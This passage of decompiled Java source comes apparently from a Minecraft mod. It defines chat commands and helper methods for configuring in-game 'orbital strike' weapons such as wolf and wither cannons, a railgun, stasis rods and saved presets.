                                                                           ctx, "val"
                                                                        );
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess((class_2168)ctx.getSource(), "Wolf Durability Set");
                                                                        return 1;
                                                                     }))
                                                               ))
                                                            .then(
                                                               ((LiteralArgumentBuilder)class_2170.method_9247("armor")
                                                                     .then(class_2170.method_9247("enabled").executes(ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).wolfArmorEnabled = true;
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess((class_2168)ctx.getSource(), "Wolf Armor Enabled");
                                                                        return 1;
                                                                     })))
                                                                  .then(class_2170.method_9247("disabled").executes(ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).wolfArmorEnabled = false;
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess((class_2168)ctx.getSource(), "Wolf Armor Disabled");
                                                                     return 1;
                                                                  }))
                                                            ))
                                                         .then(
                                                            class_2170.method_9247("delay")
                                                               .then(
                                                                  class_2170.method_9244("amount", IntegerArgumentType.integer(0, 12000))
                                                                     .executes(
                                                                        ctx -> {
                                                                           getSettings((class_2168)ctx.getSource()).wolfDelay = IntegerArgumentType.getInteger(
                                                                              ctx, "amount"
                                                                           );
                                                                           PlayerSettingsManager.save();
                                                                           sendActionBarSuccess(
                                                                              (class_2168)ctx.getSource(),
                                                                              "Wolf Cannon Delay set to "
                                                                                 + getSettings((class_2168)ctx.getSource()).wolfDelay
                                                                                 + " ticks."
                                                                           );
                                                                           return 1;
                                                                        }
                                                                     )
                                                               )
                                                         ))
                                                      .then(
                                                         ((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("effects")
                                                                  .then(
                                                                     class_2170.method_9247("list")
                                                                        .executes(
                                                                           ctx -> {
                                                                              class_3222 target = getTargetPlayer((class_2168)ctx.getSource());
                                                                              if (target != null) {
                                                                                 PlayerSettings s = getSettings(target);
                                                                                 target.method_7353(class_2561.method_43470("§6--- Wolf Effects ---"), false);
                                                                                 s.wolfEffects
                                                                                    .forEach(
                                                                                       (eff, data) -> {
                                                                                          String dur = data.duration == -1
                                                                                             ? "Infinite"
                                                                                             : data.duration / 20 + "s";
                                                                                          target.method_7353(
                                                                                             class_2561.method_43470(
                                                                                                "§7- §a"
                                                                                                   + eff
                                                                                                   + " §f(Amp: "
                                                                                                   + data.amplifier
                                                                                                   + ", Dur: "
                                                                                                   + dur
                                                                                                   + ", Hide: "
                                                                                                   + data.hideParticles
                                                                                                   + ")"
                                                                                             ),
                                                                                             false
                                                                                          );
                                                                                       }
                                                                                    );
                                                                              }

                                                                              return 1;
                                                                           }
                                                                        )
                                                                  ))
                                                               .then(
                                                                  class_2170.method_9247("remove")
                                                                     .then(
                                                                        class_2170.method_9244("effect", StringArgumentType.word())
                                                                           .suggests(
                                                                              (ctx, builder) -> class_2172.method_9265(
                                                                                 getSettings((class_2168)ctx.getSource()).wolfEffects.keySet(), builder
                                                                              )
                                                                           )
                                                                           .executes(ctx -> {
                                                                              getSettings((class_2168)ctx.getSource())
                                                                                 .wolfEffects
                                                                                 .remove(StringArgumentType.getString(ctx, "effect"));
                                                                              PlayerSettingsManager.save();
                                                                              sendActionBarSuccess((class_2168)ctx.getSource(), "Effect removed.");
                                                                              return 1;
                                                                           })
                                                                     )
                                                               ))
                                                            .then(
                                                               class_2170.method_9247("add")
                                                                  .then(
                                                                     ((RequiredArgumentBuilder)class_2170.method_9244("effect", StringArgumentType.word())
                                                                           .suggests(
                                                                              (ctx, builder) -> class_2172.method_9264(
                                                                                 class_7923.field_41174.method_10235().stream().map(loc -> loc.method_12832()),
                                                                                 builder
                                                                              )
                                                                           )
                                                                           .executes(
                                                                              ctx -> addWolfEffect(
                                                                                 ctx, StringArgumentType.getString(ctx, "effect"), "600", 0, false
                                                                              )
                                                                           ))
                                                                        .then(
                                                                           ((RequiredArgumentBuilder)class_2170.method_9244(
                                                                                    "duration", StringArgumentType.word()
                                                                                 )
                                                                                 .suggests(
                                                                                    (ctx, builder) -> class_2172.method_9253(new String[]{"infinite"}, builder)
                                                                                 )
                                                                                 .executes(
                                                                                    ctx -> addWolfEffect(
                                                                                       ctx,
                                                                                       StringArgumentType.getString(ctx, "effect"),
                                                                                       StringArgumentType.getString(ctx, "duration"),
                                                                                       0,
                                                                                       false
                                                                                    )
                                                                                 ))
                                                                              .then(
                                                                                 ((RequiredArgumentBuilder)class_2170.method_9244(
                                                                                          "amplifier", IntegerArgumentType.integer(0, 255)
                                                                                       )
                                                                                       .executes(
                                                                                          ctx -> addWolfEffect(
                                                                                             ctx,
                                                                                             StringArgumentType.getString(ctx, "effect"),
                                                                                             StringArgumentType.getString(ctx, "duration"),
                                                                                             IntegerArgumentType.getInteger(ctx, "amplifier"),
                                                                                             false
                                                                                          )
                                                                                       ))
                                                                                    .then(
                                                                                       class_2170.method_9244("hideParticles", BoolArgumentType.bool())
                                                                                          .executes(
                                                                                             ctx -> addWolfEffect(
                                                                                                ctx,
                                                                                                StringArgumentType.getString(ctx, "effect"),
                                                                                                StringArgumentType.getString(ctx, "duration"),
                                                                                                IntegerArgumentType.getInteger(ctx, "amplifier"),
                                                                                                BoolArgumentType.getBool(ctx, "hideParticles")
                                                                                             )
                                                                                          )
                                                                                    )
                                                                              )
                                                                        )
                                                                  )
                                                            )
                                                      )
                                                ))
                                             .then(
                                                ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                  "railgun"
                                                               )
                                                               .then(
                                                                  class_2170.method_9247("amount")
                                                                     .then(
                                                                        class_2170.method_9244("amount", IntegerArgumentType.integer(1, 1000))
                                                                           .executes(
                                                                              ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).arrowAmount = IntegerArgumentType.getInteger(
                                                                                    ctx, "amount"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess(
                                                                                    (class_2168)ctx.getSource(),
                                                                                    "Arrow Cannon Amount set to "
                                                                                       + getSettings((class_2168)ctx.getSource()).arrowAmount
                                                                                 );
                                                                                 return 1;
                                                                              }
                                                                           )
                                                                     )
                                                               ))
                                                            .then(
                                                               class_2170.method_9247("durability")
                                                                  .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).railgunDurability = IntegerArgumentType.getInteger(
                                                                        ctx, "val"
                                                                     );
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess((class_2168)ctx.getSource(), "Railgun Durability Set");
                                                                     return 1;
                                                                  }))
                                                            ))
                                                         .then(
                                                            class_2170.method_9247("delay")
                                                               .then(
                                                                  class_2170.method_9244("amount", IntegerArgumentType.integer(0, 12000))
                                                                     .executes(
                                                                        ctx -> {
                                                                           getSettings((class_2168)ctx.getSource()).arrowDelay = IntegerArgumentType.getInteger(
                                                                              ctx, "amount"
                                                                           );
                                                                           PlayerSettingsManager.save();
                                                                           sendActionBarSuccess(
                                                                              (class_2168)ctx.getSource(),
                                                                              "Arrow Cannon Delay set to "
                                                                                 + getSettings((class_2168)ctx.getSource()).arrowDelay
                                                                                 + " ticks."
                                                                           );
                                                                           return 1;
                                                                        }
                                                                     )
                                                               )
                                                         ))
                                                      .then(
                                                         class_2170.method_9247("accuracy")
                                                            .then(
                                                               class_2170.method_9244("val", FloatArgumentType.floatArg(0.0F))
                                                                  .executes(
                                                                     ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).railgunAccuracy = FloatArgumentType.getFloat(
                                                                           ctx, "val"
                                                                        );
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess(
                                                                           (class_2168)ctx.getSource(),
                                                                           "Railgun Accuracy set to "
                                                                              + getSettings((class_2168)ctx.getSource()).railgunAccuracy
                                                                        );
                                                                        return 1;
                                                                     }
                                                                  )
                                                            )
                                                      ))
                                                   .then(
                                                      class_2170.method_9247("precision")
                                                         .then(
                                                            class_2170.method_9244("val", FloatArgumentType.floatArg(0.0F))
                                                               .executes(
                                                                  ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).railgunPrecision = FloatArgumentType.getFloat(
                                                                        ctx, "val"
                                                                     );
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess(
                                                                        (class_2168)ctx.getSource(),
                                                                        "Railgun Precision set to " + getSettings((class_2168)ctx.getSource()).railgunPrecision
                                                                     );
                                                                     return 1;
                                                                  }
                                                               )
                                                         )
                                                   )
                                             ))
                                          .then(
                                             ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                  "withercannon"
                                                               )
                                                               .then(
                                                                  class_2170.method_9247("density")
                                                                     .then(
                                                                        class_2170.method_9244("amount", FloatArgumentType.floatArg(1.0F, 10.0F))
                                                                           .executes(
                                                                              ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).witherDensity = FloatArgumentType.getFloat(
                                                                                    ctx, "amount"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess(
                                                                                    (class_2168)ctx.getSource(),
                                                                                    "Wither Cannon Density set to "
                                                                                       + getSettings((class_2168)ctx.getSource()).witherDensity
                                                                                 );
                                                                                 return 1;
                                                                              }
                                                                           )
                                                                     )
                                                               ))
                                                            .then(
                                                               class_2170.method_9247("durability")
                                                                  .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).witherDurability = IntegerArgumentType.getInteger(
                                                                        ctx, "val"
                                                                     );
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess((class_2168)ctx.getSource(), "Wither Durability Set");
                                                                     return 1;
                                                                  }))
                                                            ))
                                                         .then(
                                                            class_2170.method_9247("delay")
                                                               .then(
                                                                  class_2170.method_9244("val", FloatArgumentType.floatArg(0.0F, 12000.0F)).executes(ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).witherDelay = FloatArgumentType.getFloat(
                                                                        ctx, "val"
                                                                     );
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess(
                                                                        (class_2168)ctx.getSource(),
                                                                        "Wither Delay Set to " + getSettings((class_2168)ctx.getSource()).witherDelay
                                                                     );
                                                                     return 1;
                                                                  })
                                                               )
                                                         ))
                                                      .then(
                                                         class_2170.method_9247("interval")
                                                            .then(
                                                               class_2170.method_9244("val", FloatArgumentType.floatArg(0.0F, 12000.0F))
                                                                  .executes(
                                                                     ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).witherInterval = FloatArgumentType.getFloat(
                                                                           ctx, "val"
                                                                        );
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess(
                                                                           (class_2168)ctx.getSource(),
                                                                           "Wither Interval Set to " + getSettings((class_2168)ctx.getSource()).witherInterval
                                                                        );
                                                                        return 1;
                                                                     }
                                                                  )
                                                            )
                                                      ))
                                                   .then(
                                                      class_2170.method_9247("range")
                                                         .then(class_2170.method_9244("val", FloatArgumentType.floatArg(0.0F, 1000.0F)).executes(ctx -> {
                                                            getSettings((class_2168)ctx.getSource()).witherRange = FloatArgumentType.getFloat(ctx, "val");
                                                            PlayerSettingsManager.save();
                                                            sendActionBarSuccess(
                                                               (class_2168)ctx.getSource(),
                                                               "Wither Range Set to " + getSettings((class_2168)ctx.getSource()).witherRange
                                                            );
                                                            return 1;
                                                         }))
                                                   ))
                                                .then(
                                                   class_2170.method_9247("shots-amount")
                                                      .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 100)).executes(ctx -> {
                                                         getSettings((class_2168)ctx.getSource()).witherShotsAmount = IntegerArgumentType.getInteger(ctx, "val");
                                                         PlayerSettingsManager.save();
                                                         sendActionBarSuccess(
                                                            (class_2168)ctx.getSource(),
                                                            "Wither Shots Set to " + getSettings((class_2168)ctx.getSource()).witherShotsAmount
                                                         );
                                                         return 1;
                                                      }))
                                                )
                                          ))
                                       .then(
                                          ((LiteralArgumentBuilder)class_2170.method_9247("stasis")
                                                .then(
                                                   class_2170.method_9247("delay")
                                                      .then(
                                                         class_2170.method_9244("amount", IntegerArgumentType.integer(0, 12000))
                                                            .executes(
                                                               ctx -> {
                                                                  getSettings((class_2168)ctx.getSource()).stasisDelay = IntegerArgumentType.getInteger(
                                                                     ctx, "amount"
                                                                  );
                                                                  PlayerSettingsManager.save();
                                                                  sendActionBarSuccess(
                                                                     (class_2168)ctx.getSource(),
                                                                     "Stasis Delay set to " + getSettings((class_2168)ctx.getSource()).stasisDelay + " ticks."
                                                                  );
                                                                  return 1;
                                                               }
                                                            )
                                                      )
                                                ))
                                             .then(
                                                class_2170.method_9247("durability")
                                                   .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                      getSettings((class_2168)ctx.getSource()).stasisDurability = IntegerArgumentType.getInteger(ctx, "val");
                                                      PlayerSettingsManager.save();
                                                      sendActionBarSuccess((class_2168)ctx.getSource(), "Stasis Durability Set");
                                                      return 1;
                                                   }))
                                             )
                                       )
                                 ))
                              .then(((LiteralArgumentBuilder)class_2170.method_9247("feedback").then(class_2170.method_9247("enabled").executes(ctx -> {
                                 getSettings((class_2168)ctx.getSource()).chatFeedback = true;
                                 PlayerSettingsManager.save();
                                 sendActionBarSuccess((class_2168)ctx.getSource(), "Chat Feedback Enabled");
                                 return 1;
                              }))).then(class_2170.method_9247("disabled").executes(ctx -> {
                                 getSettings((class_2168)ctx.getSource()).chatFeedback = false;
                                 PlayerSettingsManager.save();
                                 sendActionBarSuccess((class_2168)ctx.getSource(), "Chat Feedback Disabled");
                                 return 1;
                              }))))
                           .then(((LiteralArgumentBuilder)class_2170.method_9247("warnings").then(class_2170.method_9247("enabled").executes(ctx -> {
                              getSettings((class_2168)ctx.getSource()).chatWarnings = true;
                              PlayerSettingsManager.save();
                              sendActionBarSuccess((class_2168)ctx.getSource(), "Chat Warnings Enabled");
                              return 1;
                           }))).then(class_2170.method_9247("disabled").executes(ctx -> {
                              getSettings((class_2168)ctx.getSource()).chatWarnings = false;
                              PlayerSettingsManager.save();
                              sendActionBarSuccess((class_2168)ctx.getSource(), "Chat Warnings Disabled");
                              return 1;
                           }))))
                        .then(
                           class_2170.method_9247("displayName")
                              .then(
                                 class_2170.method_9244("type", StringArgumentType.word())
                                    .suggests(
                                       (ctx, builder) -> class_2172.method_9253(
                                          new String[]{"stab", "nuke", "wolf", "railgun", "wither", "mafia", "stasis", "thorns", "stasistotem", "boss"},
                                          builder
                                       )
                                    )
                                    .then(class_2170.method_9244("name", StringArgumentType.greedyString()).executes(ctx -> {
                                       PlayerSettings s = getSettings((class_2168)ctx.getSource());
                                       String t = StringArgumentType.getString(ctx, "type").toLowerCase();
                                       String n = StringArgumentType.getString(ctx, "name");
                                       switch (t) {
                                          case "stab":
                                             s.stabName = n;
                                             break;
                                          case "nuke":
                                             s.nukeName = n;
                                             break;
                                          case "stasis":
                                             s.stasisName = n;
                                             break;
                                          case "wolf":
                                             s.wolfName = n;
                                             break;
                                          case "railgun":
                                             s.railgunName = n;
                                             break;
                                          case "wither":
                                             s.witherName = n;
                                             break;
                                          case "mafia":
                                             s.mafiaName = n;
                                             break;
                                          case "thorns":
                                             s.thornsName = n;
                                             break;
                                          case "stasistotem":
                                             s.stasisTotemName = n;
                                             break;
                                          case "boss":
                                             s.bossName = n;
                                       }

                                       PlayerSettingsManager.save();
                                       sendActionBarSuccess((class_2168)ctx.getSource(), "Display name updated to: " + n);
                                       return 1;
                                    }))
                              )
                        ))
                     .then(
                        ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("preset")
                                    .requires(source -> source.method_9228() instanceof class_3222))
                                 .then(class_2170.method_9247("save").then(class_2170.method_9244("name", StringArgumentType.word()).executes(ctx -> {
                                    class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                    String name = StringArgumentType.getString(ctx, "name");
                                    PlayerSettings current = getSettings(p);
                                    PlayerSettings copy = (PlayerSettings)new Gson().fromJson(new Gson().toJson(current), PlayerSettings.class);
                                    ((Map)PlayerSettingsManager.presets.computeIfAbsent(p.method_5667(), k -> new HashMap())).put(name, copy);
                                    PlayerSettingsManager.savePresets();
                                    sendActionBarSuccess((class_2168)ctx.getSource(), "§aPreset '" + name + "' saved globally.");
                                    return 1;
                                 }))))
                              .then(
                                 class_2170.method_9247("apply")
                                    .then(
                                       class_2170.method_9244("name", StringArgumentType.word())
                                          .suggests(
                                             (ctx, builder) -> class_2172.method_9265(
                                                ((Map)PlayerSettingsManager.presets
                                                      .getOrDefault(((class_2168)ctx.getSource()).method_9207().method_5667(), new HashMap()))
                                                   .keySet(),
                                                builder
                                             )
                                          )
                                          .executes(ctx -> {
                                             class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                             String name = StringArgumentType.getString(ctx, "name");
                                             Map<String, PlayerSettings> userPresets = (Map<String, PlayerSettings>)PlayerSettingsManager.presets
                                                .get(p.method_5667());
                                             if (userPresets != null && userPresets.containsKey(name)) {
                                                PlayerSettings loaded = (PlayerSettings)userPresets.get(name);
                                                PlayerSettings copy = (PlayerSettings)new Gson().fromJson(new Gson().toJson(loaded), PlayerSettings.class);
                                                PlayerSettingsManager.set(p.method_5667(), copy);
                                                PlayerSettingsManager.save();
                                                sendActionBarSuccess((class_2168)ctx.getSource(), "§aPreset '" + name + "' applied.");
                                                return 1;
                                             } else {
                                                sendActionBarError((class_2168)ctx.getSource(), "§cPreset not found.");
                                                return 0;
                                             }
                                          })
                                    )
                              ))
                           .then(
                              class_2170.method_9247("remove")
                                 .then(
                                    class_2170.method_9244("name", StringArgumentType.word())
                                       .suggests(
                                          (ctx, builder) -> class_2172.method_9265(
                                             ((Map)PlayerSettingsManager.presets
                                                   .getOrDefault(((class_2168)ctx.getSource()).method_9207().method_5667(), new HashMap()))
                                                .keySet(),
                                             builder
                                          )
                                       )
                                       .executes(ctx -> {
                                          class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                          String name = StringArgumentType.getString(ctx, "name");
                                          Map<String, PlayerSettings> userPresets = (Map<String, PlayerSettings>)PlayerSettingsManager.presets
                                             .get(p.method_5667());
                                          if (userPresets != null && userPresets.remove(name) != null) {
                                             PlayerSettingsManager.savePresets();
                                             sendActionBarSuccess((class_2168)ctx.getSource(), "§aPreset '" + name + "' removed.");
                                             return 1;
                                          } else {
                                             sendActionBarError((class_2168)ctx.getSource(), "§cPreset not found.");
                                             return 0;
                                          }
                                       })
                                 )
                           )
                     ))
                  .then(class_2170.method_9247("reset").executes(ctx -> {
                     getSettings((class_2168)ctx.getSource()).reset();
                     PlayerSettingsManager.save();
                     sendActionBarSuccess((class_2168)ctx.getSource(), "All Orbital settings reset to default.");
                     return 1;
                  }))
            )
      );
   }

   public static UUID getRodUUID(class_1799 stack) {
      if (stack.method_7960()) {
         return null;
      } else {
         class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
         class_2487 tag = data.method_57461();
         if (tag.method_10545("OrbitalIDMost") && tag.method_10545("OrbitalIDLeast")) {
            long most = (Long)tag.method_10537("OrbitalIDMost").orElse(0L);
            long least = (Long)tag.method_10537("OrbitalIDLeast").orElse(0L);
            return new UUID(most, least);
         } else {
            return null;
         }
      }
   }

   private static int addWolfEffect(CommandContext<class_2168> ctx, String effect, String durStr, int amplifier, boolean hideParticles) throws CommandSyntaxException {
      int duration = durStr.equalsIgnoreCase("infinite") ? -1 : Integer.parseInt(durStr);
      getSettings(((class_2168)ctx.getSource()).method_9207()).wolfEffects.put(effect, new EffectData(duration, amplifier, hideParticles));
      PlayerSettingsManager.save();
      sendActionBarSuccess((class_2168)ctx.getSource(), "§aEffect added.");
      return 1;
   }

   private static int executeGiveOrbital(CommandContext<class_2168> ctx, int amount, boolean isInfinite) throws CommandSyntaxException {
      String type = StringArgumentType.getString(ctx, "type");
      class_3222 player = ((class_2168)ctx.getSource()).method_9228() instanceof class_3222 p ? p : null;
      String name = getRodDisplayName(player, type);
      return giveOrbitalRod((class_2168)ctx.getSource(), class_2186.method_9312(ctx, "targets"), type, name, amount, isInfinite);
   }

   private static int executeGiveStasis(CommandContext<class_2168> ctx, class_243 pos, int amount, boolean isInfinite) throws CommandSyntaxException {
      class_243 finalPos = pos != null ? pos : ((class_2168)ctx.getSource()).method_9222();
      return giveStasisRod((class_2168)ctx.getSource(), class_2186.method_9312(ctx, "targets"), finalPos, amount, isInfinite);
   }

   private static int executeGiveStasisTotem(CommandContext<class_2168> ctx, int amount, class_243 customPos) throws CommandSyntaxException {
      Collection<class_3222> targets = class_2186.method_9312(ctx, "targets");
      class_243 finalPos = customPos != null ? customPos : ((class_2168)ctx.getSource()).method_9222();
      String coords = ((class_2168)ctx.getSource()).method_9225().method_27983().method_29177().toString()
         + ","
         + finalPos.field_1352
         + ","
         + finalPos.field_1351
         + ","
         + finalPos.field_1350;

      for (class_3222 p : targets) {
         for (int i = 0; i < amount; i++) {
            class_1799 totem = new class_1799(class_1802.field_8288);
            String customName = getSettings(p).stasisTotemName;
            if (customName != null && !customName.isEmpty()) {
               totem.method_57379(class_9334.field_49631, class_2561.method_43470(customName).method_27692(class_124.field_1075));
            }

            setStasisTotemCoords(totem, coords);
            p.method_31548().method_7394(totem);
         }
      }

      sendActionBarSuccess((class_2168)ctx.getSource(), "§bGiven " + amount + " Stasis Totem(s) linked to " + formatVec3(finalPos));
      return 1;
   }

   public static boolean isInfinite(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      return (Boolean)data.method_57461().method_10577("OrbitalInfinite").orElse(false);
   }

   public static void setInfinite(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10556("OrbitalInfinite", true);
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   private static String getRodDisplayName(class_1657 player, String type) {
      PlayerSettings s = getSettings(player);

      return switch (type.toLowerCase()) {
         case "wolf" -> s.wolfName;
         case "stasis" -> s.stasisName;
         case "nuke" -> s.nukeName;
         case "stab" -> s.stabName;
         case "railgun" -> s.railgunName;
         case "wither" -> s.witherName;
         case "mafia" -> s.mafiaName;
         case "boss" -> s.bossName;
         default -> type.substring(0, 1).toUpperCase() + type.substring(1);
      };
   }

   private static int setProximityMessage(class_2168 source, boolean enabled) {
      OrbitalConfig.get().proximityMessages = enabled;
      OrbitalConfig.save();
      sendActionBarSuccess(source, "§eProximity Message System: " + (enabled ? "ENABLED" : "DISABLED"));
      return 1;
   }

   private static int giveUnifiedRod(class_2168 source, Collection<class_3222> targets, String type, int amount, boolean isFixed, boolean isInfinite) {
      type = type.toLowerCase();
      if (!List.of("stab", "nuke", "wolf", "stasis", "railgun", "wither", "mafia", "boss").contains(type)) {
         sendActionBarError(source, "§cInvalid Orbital Type. Use stab, nuke, wolf, wither, mafia, stasis, railgun, or boss.");
         return 0;
      }

      class_243 pos = source.method_9222();
      if (type.equals("stasis")) {
         return giveStasisRod(source, targets, pos, amount, isInfinite);
      }

      String displayName = type.substring(0, 1).toUpperCase() + type.substring(1);
      if (!type.equals("wolf")) {
         displayName = displayName + " Shot";
      }

      return giveOrbitalRod(source, targets, type, displayName, amount, isInfinite);
   }

   private static int setGlobalRod(class_2168 source, RodActivation mode) {
      OrbitalConfig.get().rodActivation = mode;
      OrbitalConfig.save();
      sendActionBarSuccess(source, "§eGlobal Rod Activation set to: " + mode.name());
      return 1;
   }

   public static void startThornsSession(class_3218 level, List<class_3222> targets, int delay, int interval) {
      List<UUID> vids = new ArrayList();

      for (class_3222 p : targets) {
         vids.add(p.method_5667());
      }

      activeThorns.add(new OrbitalStrike.ThornsSession(level, vids, delay, interval));
   }

   public static void onServerTick(MinecraftServer server) {
      long currentTick = server.method_3780();
      if (currentTick != lastProcessedTick) {
         lastProcessedTick = currentTick;
         if (!pendingTasks.isEmpty()) {
            scheduledTasks.addAll(pendingTasks);
            pendingTasks.clear();
         }

         Iterator<OrbitalStrike.TickTask> taskIterator = scheduledTasks.iterator();

         while (taskIterator.hasNext()) {
            OrbitalStrike.TickTask task = (OrbitalStrike.TickTask)taskIterator.next();
            task.delayRemaining--;
            if (task.delayRemaining <= 0) {
               try {
                  task.action.run();
               } catch (Exception e) {
                  e.printStackTrace();
               }

               taskIterator.remove();
            }
         }

         Iterator<OrbitalStrike.StabChain> chainIterator = activeStabChains.iterator();

         while (chainIterator.hasNext()) {
            OrbitalStrike.StabChain chain = (OrbitalStrike.StabChain)chainIterator.next();
            if (chain.trackingEntity != null) {
               class_1297 entity = chain.level.method_66347(chain.trackingEntity);
               if (entity != null && entity.method_5805()) {
                  continue;
               }

               chain.trackingEntity = null;
            }

            if (!chain.targets.isEmpty()) {
               class_243 target = (class_243)chain.targets.poll();
               chain.trackingEntity = runStabLogic(chain.level, target.field_1352, target.field_1351, target.field_1350, chain.depth, chain.settings);
            } else {
               chainIterator.remove();
            }
         }

         Iterator<OrbitalStrike.ThornsSession> thornsIt = activeThorns.iterator();

         while (thornsIt.hasNext()) {
            OrbitalStrike.ThornsSession session = (OrbitalStrike.ThornsSession)thornsIt.next();
            if (session.delayRemaining > 0) {
               session.delayRemaining--;
            } else if (session.tickTimer > 0) {
               session.tickTimer--;
            } else {
               session.tickTimer = session.interval;
               boolean anyAlive = false;
               class_1642 ghostZombie = new class_1642(class_1299.field_6051, session.level);
               Iterator<UUID> vIt = session.victims.iterator();

               while (vIt.hasNext()) {
                  UUID vid = (UUID)vIt.next();
                  class_3222 victim = server.method_3760().method_14602(vid);
                  if (victim != null && victim.method_5805()) {
                     anyAlive = true;
                     session.level
                        .method_43128(
                           null,
                           victim.method_23317(),
                           victim.method_23318(),
                           victim.method_23321(),
                           class_3417.field_14663,
                           class_3419.field_15248,
                           1.5F,
                           session.level.field_9229.method_43057() * 0.4F + 0.8F
                        );
                     victim.method_64419(session.level.method_48963().method_48818(ghostZombie), 4.0F);
                  } else {
                     vIt.remove();
                  }
               }

               if (!anyAlive) {
                  thornsIt.remove();
               }
            }
         }
      }
   }

   public static void runSyncedDelayed(class_3218 level, int delayTicks, Runnable action) {
      if (delayTicks <= 0) {
         try {
            action.run();
         } catch (Exception e) {
            e.printStackTrace();
         }
      } else {
         pendingTasks.add(new OrbitalStrike.TickTask(delayTicks, action));
      }
   }

   public static String getRodMode(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      return (String)tag.method_10558("OrbitalMode").orElse(null);
   }

   public static void setRodMode(class_1799 stack, String mode) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10582("OrbitalMode", mode);
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   public static boolean hasRodMode(class_1799 stack) {
      return getRodMode(stack) != null;
   }

   public static void removeRodMode(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10551("OrbitalMode");
      tag.method_10551("OrbitalMachinePos");
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   public static String getStasisCoords(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      return (String)tag.method_10558("StasisCoords").orElse(null);
   }

   public static void setStasisCoords(class_1799 stack, String coords) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10582("StasisCoords", coords);
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   public static boolean hasStasisCoords(class_1799 stack) {
      return getStasisCoords(stack) != null;
   }

   public static void removeStasisCoords(class_1799 stack) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10551("StasisCoords");
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   private static PlayerSettings getSettings(class_2168 source) {
      return source.method_9228() instanceof class_3222 player
         ? PlayerSettingsManager.get(player)
         : PlayerSettingsManager.get(PlayerSettingsManager.COMMAND_BLOCK_UUID);
   }

   private static PlayerSettings getSettings(class_1657 player) {
      return player == null ? PlayerSettingsManager.get(PlayerSettingsManager.COMMAND_BLOCK_UUID) : PlayerSettingsManager.get((class_3222)player);
   }

   private static class_3222 getTargetPlayer(class_2168 source) {
      if (source.method_9228() instanceof class_3222 player) {
         return player;
      } else {
         class_1657 nearest = source.method_9225()
            .method_18459(source.method_9222().field_1352, source.method_9222().field_1351, source.method_9222().field_1350, -1.0, false);
         return (class_3222)nearest;
      }
   }

   public static boolean performStasis(class_3218 level, class_3222 player, class_1799 stack) {
      String coordsStr = getStasisCoords(stack);
      if (coordsStr == null) {
         return false;
      }

      String[] parts = coordsStr.split(",");
      String tempDimStr = null;
      double tempX = 0.0;
      double tempY = 0.0;
      double tempZ = 0.0;

      try {
         if (parts.length == 4) {
            tempDimStr = parts[0];
            tempX = Double.parseDouble(parts[1]);
            tempY = Double.parseDouble(parts[2]);
            tempZ = Double.parseDouble(parts[3]);
         } else {
            if (parts.length != 3) {
               return false;
            }

            tempX = Double.parseDouble(parts[0]);
            tempY = Double.parseDouble(parts[1]);
            tempZ = Double.parseDouble(parts[2]);
         }
      } catch (Exception e) {
         return false;
      }

      String dimStr = tempDimStr;
      double x = tempX;
      double y = tempY;
